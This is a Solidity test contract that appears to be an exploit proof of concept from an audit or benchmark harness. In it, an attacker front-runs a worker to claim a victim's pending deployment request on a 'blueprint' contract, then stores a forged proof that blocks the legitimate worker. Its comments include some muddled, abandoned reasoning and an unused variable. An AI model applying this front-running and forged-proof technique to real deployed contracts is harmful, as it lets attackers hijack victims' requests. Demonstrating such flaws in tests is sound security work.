// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L07_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address legitWorker = makeAddr("legitWorker");
    address attacker = makeAddr("attacker");

    function _setup() private {
        // victim creates two projects with open deployment requests
        vm.startPrank(victim);
        blueprint.createProjectIDAndDeploymentRequest(keccak256("projA"), "propA", "https://server");
        blueprint.createProjectIDAndDeploymentRequest(keccak256("projB"), "propB", "https://server");
        vm.stopPrank();
    }

    function _workerPickup(bytes32 pid, bytes32 rid) private returns (bool ok) {
        vm.prank(legitWorker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, rid)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1); // attacker must claim the request before the legit worker
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setup();

        bytes32 pidA = keccak256("projA");
        bytes32 pidB = keccak256("projB");
        bytes32 ridA = blueprint.getLatestDeploymentRequestID(victim);
        // note: latest is projB's; recover A's via event-free approach: recreate order
        // projB request is latest; projA request was created first, so re-derive by creating again is not possible.
        // Instead: use latest (projB) as the attack target and create a fresh one for the "before" probe.
        bytes32 ridB = blueprint.getLatestDeploymentRequestID(victim);

        // BEFORE: legitimate worker picks up a fresh request (projA's) successfully
        // find ridA: it differs from ridB; query by trying both requests created in same block is ambiguous,
        // so instead create a fresh probe project for the "before" probe.
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(keccak256("projProbe"), "propP", "https://server");
        bytes32 ridP = blueprint.getLatestDeploymentRequestID(victim);
        bool okBefore = _workerPickup(keccak256("projProbe"), ridP);
        assertTrue(okBefore, "probe before failed");

        // ATTACK: attacker front-runs and claims victim's pending request, then forges a proof
        vm.startPrank(attacker);
        bool ok = blueprint.submitDeploymentRequest(pidB, ridB);
        assertTrue(ok, "attacker could not claim request");
        blueprint.submitProofOfDeployment(pidB, ridB, "forged-proof");
        vm.stopPrank();

        // forged proof stored, status GeneratedProof
        assertEq(blueprint.getDeploymentProof(ridB), "forged-proof", "proof not forged");

        // AFTER: fresh legitimate worker pickup of the victim's request now reverts
        bool okAfter = _workerPickup(pidB, ridB);
        assertFalse(okAfter, "worker still able to pick up after attack");
    }
}
